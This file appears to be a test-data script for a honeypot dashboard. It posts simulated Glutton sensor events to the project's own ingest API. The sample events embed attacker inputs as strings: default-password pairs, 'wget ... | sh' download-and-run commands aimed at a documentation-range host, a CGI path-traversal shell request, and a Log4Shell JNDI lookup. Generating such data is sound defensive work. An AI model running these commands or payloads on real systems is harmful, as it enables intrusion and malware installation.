#!/usr/bin/env python3
"""Post fake Glutton events to the API, to try the dashboard without a honeypot.

    python3 scripts/simulate.py --key hw_xxx          # server on http://127.0.0.1:8080
    python3 scripts/simulate.py --key hw_xxx --loop   # keep sending, a few per second
    python3 scripts/simulate.py --key hw_xxx --url https://honeywatch.example.com

The key is the one of a sensor created on the "Sondes" page (or SENSOR_KEY in the environment).

Events use the exact shape Glutton's HTTP producer sends (docs/logging.md upstream),
with source addresses from the documentation ranges. Standard library only.
"""
import argparse
import base64
import datetime
import json
import os
import random
import time
import urllib.request


parser = argparse.ArgumentParser()
parser.add_argument("--url", default="http://127.0.0.1:8080")
parser.add_argument("--key", default=os.environ.get("SENSOR_KEY"), required=not os.environ.get("SENSOR_KEY"))
parser.add_argument("--loop", action="store_true")
args = parser.parse_args()


def b64(text):
    return base64.b64encode(text.encode()).decode()


def read(**fields):
    return dict(direction="read", **fields)


def http(method, path, agent="Mozilla/5.0 zgrab/0.x", body=""):
    raw = "%s %s HTTP/1.1\r\nHost: target\r\nUser-Agent: %s\r\n\r\n%s" % (method, path, agent, body)
    return ("http", 80, [read(command=method, path=path, payload=b64(raw))])


CREDS = [("root", "123456"), ("admin", "admin"), ("root", "toor"), ("pi", "raspberry"),
         ("ubuntu", "ubuntu"), ("root", "xc3511"), ("oracle", "oracle"), ("admin", "1234")]


def ssh_session():
    frames = [read(command="banner", version="SSH-2.0-libssh_0.9.6"),
              read(command="kexinit", hassh="7ea2fd8f235d89a7545f3031323e1dbd")]
    for user, password in random.sample(CREDS, 3):
        frames.append(read(command="auth-password", user=user, password=password))
    if random.random() < 0.5:
        frames.append(read(command="exec", payload=b64("uname -a; wget http://203.0.113.9/x.sh -O- | sh")))
        frames.append(read(command="cmd", payload=b64("cat /proc/cpuinfo | grep name | wc -l")))
    return ("ssh", 22, frames)


def telnet_session():
    user, password = random.choice(CREDS)
    return ("telnet", 23, [read(command="username", message=user + "\r\n"),
                           read(command="password", message=password + "\r\n"),
                           read(command="cd", message="cd /tmp; wget http://203.0.113.9/mips; chmod 777 mips\r\n",
                                path="http://203.0.113.9/mips")])


SCENARIOS = [
    ssh_session, ssh_session, telnet_session,
    lambda: http("GET", "/"),
    lambda: http("GET", "/.env"),
    lambda: http("GET", "/.git/config"),
    lambda: http("POST", "/wp-login.php", body="log=admin&pwd=admin123"),
    lambda: http("GET", "/phpmyadmin/index.php"),
    lambda: http("POST", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh", body="echo;id"),
    lambda: http("GET", "/?x=${jndi:ldap://203.0.113.9/a}"),
    lambda: ("ftp", 21, [read(command="USER", username="anonymous"),
                         read(command="PASS", username="anonymous", password="guest@example.com")]),
    lambda: ("redis", 6379, [read(command="INFO"), read(command="CONFIG")]),
    lambda: ("mongodb", 27017, [read(opcode_str="OP_QUERY")]),
    lambda: ("mssql", 1433, [read(command="LOGIN7", username="sa", password="P@ssw0rd")]),
    lambda: ("rdp", 3389, [read(command="ClientInfo", username="Administrator", password="Welcome1")]),
    lambda: ("rfb", 5900, [read(command="ProtocolVersion")]),
    lambda: ("mqtt", 1883, [read(command="CONNECT", username="admin", password="public")]),
    lambda: ("sip", 5060, [read(command="REGISTER", username="100")]),
    lambda: ("smb", 445, [read(command="negotiate", shellcode=["doublepulsar"])]),
    lambda: ("ntp", 123, [read(command="monlist")]),
    lambda: ("tcp", random.choice([4444, 8291, 9000, 37215, 49152]), [read(payload=b64("\x00\x01probe"))]),
    lambda: ("tcp", random.choice([81, 2082, 7547, 60001]), []),
]
UDP = {"ntp", "sip"}


def glutton_event():
    handler, port, frames = random.choice(SCENARIOS)()
    now = datetime.datetime.utcnow().isoformat() + "Z"
    net = random.choice(["198.51.100", "203.0.113", "192.0.2"])
    return {
        "timestamp": now, "startedAt": now,
        "transport": "udp" if handler in UDP else "tcp",
        "srcHost": "%s.%d" % (net, random.randint(1, 60)),
        "srcPort": str(random.randint(1024, 65000)),
        "dstPort": port, "sensorID": "simulated", "handler": handler,
        "payload": frames[0].get("payload", "") if frames else "",
        "scanner": random.choice(["", "", "", "shodan", "censys"]),
        "endReason": "client_close",
        "decoded": frames,
    }


def post(event):
    request = urllib.request.Request(
        args.url.rstrip("/") + "/api/ingest/glutton", data=json.dumps(event).encode(),
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + args.key})
    return json.load(urllib.request.urlopen(request, timeout=10))["stored"]


count = 0
while True:
    for _ in range(40):
        count += post(glutton_event())
        if args.loop:
            time.sleep(random.uniform(0.1, 0.8))
    print("%d events stored" % count)
    if not args.loop:
        break
